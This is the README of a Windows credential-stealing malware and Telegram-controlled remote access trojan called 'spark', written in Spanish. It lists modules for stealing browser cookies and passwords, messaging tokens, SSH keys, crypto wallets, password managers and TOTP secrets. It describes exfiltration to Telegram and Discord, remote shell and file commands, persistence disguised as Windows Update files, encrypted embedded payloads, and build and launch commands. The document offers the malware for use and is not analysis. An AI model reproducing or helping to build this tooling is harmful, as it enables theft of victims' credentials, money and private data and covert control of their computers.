# spark

Agente Windows en C++17: robo de credenciales y datos + exfiltración + RAT residente controlado por Telegram, con exfiltración espejo opcional a Discord.

Dos formatos de despliegue con el mismo núcleo (`SPARK_COMMON`):

- `spark.exe` — ejecutable autónomo.
- `spark.dll` — `rundll32 spark.dll,Run` (residente) / `rundll32 spark.dll,StealOnce` (una sola pasada, sin persistencia ni residencia).

## Módulos

| Área | Módulo(s) |
|---|---|
| Navegadores Chromium (cookies, logins, historial; AppBound v20 + Edge elevator) | `browser`, `appbound`, `inject`, `fhandle`, `abdec` |
| Navegadores Gecko (Firefox / Zen / Floorp / WaterFox / LibreWolf vía NSS) | `gecko` |
| Telegram / Discord (sesiones, tokens) | `tgsteal`, `dtoken`, `telegram`, `discord` |
| SSH, wallets cripto, Exodus, gaming | `ssh`, `crypto`, `exodus`, `gaming` |
| WiFi, VPN, mail, gestores de contraseñas, TOTP, corp | `wifi`, `vpn`, `mail`, `passman`, `totp`, `corp` |
| Archivos (Desktop / Documents / Downloads / USB) | `files` |
| Clipboard, screenshot, sysinfo, geo | `clipboard`, `screenshot`, `sysinfo`, `geo` |
| Empaquetado y exfiltración (zip único) | `package`, `report` |
| RAT residente + persistencia | `rat`, `stealpass` |

Red (`net/`): `http` (WinHTTP), `multipart`. Utilidades (`utils/`): `str`, `url`, `crypto`. SQLite/JSON mínimos propios: `minidb`, `minijson`.

## RAT (Telegram)

Al arrancar hace una pasada de robo+exfiltración y entra en loop `getUpdates`. Si ya hay un residente vivo, hace solo la pasada única y sale. Direccionamiento por objetivo: `user`, `host`, `user@host` (case-insensitive) o `all` para broadcast.

Comandos (`/help` los lista en el bot):

```text
/help
/shell <t> <comando>            shell con cwd pegajoso (salida OEM→UTF-8)
/execute <t> [args] +exe adjunto
/steal <t>                      pasada de robo+exfil bajo demanda
/download <t> <remote_path>
/upload <t> [dest] +fichero adjunto
/shot <t>                       screenshot
/ps <t> | /kill <t> <pid>
/persist <t> [fix]
/update <t> +exe adjunto        reemplaza el binario y relanza
/uninstall <t>
```

Persistencia (best effort): copia en `%APPDATA%\Microsoft\Windows\Update\` (`wuauclt.exe` / `wuaueng.dll` en modo DLL) + clave `Run` en HKCU (la DLL vía `rundll32`). Instancia única por mutex.

## Configuración

`src/config.h`:

```cpp
inline const std::string TG_TOKEN = "...";   // token del bot
inline const std::string TG_CHAT = "...";    // chat id operador
inline const std::string DC_WEBHOOK = "..."; // webhook espejo
inline const bool EXFIL_DC = true;           // false = solo Telegram
```

## Compilación

Requiere Windows con MSVC 2022 (`cl`, solo para `abdec.dll`) y MinGW (`g++`). Salida en `build/` (ignorado por git, igual que `*.exe`/`*.dll`).

```powershell
.\build.ps1
```

Pasos: compila `abdec.dll` → la cifra a `build/abdec_blob.cpp` (`tools/enc_abdec.ps1`, array `kAbdec` embebido) → compila `build/spark.exe` y `build/spark.dll` estáticos (`-static-libstdc++ -static-libgcc -s`).

Vía CMake (misma salida):

```powershell
cmake -B build -G "MinGW Makefiles" ; cmake --build build
```

`tools/` incluye además `tgtest.cpp` / `tgtest_google.cpp` (pruebas de exfiltración a Telegram).

## Uso

```cmd
spark.exe
rundll32 spark.dll,Run
rundll32 spark.dll,StealOnce
```
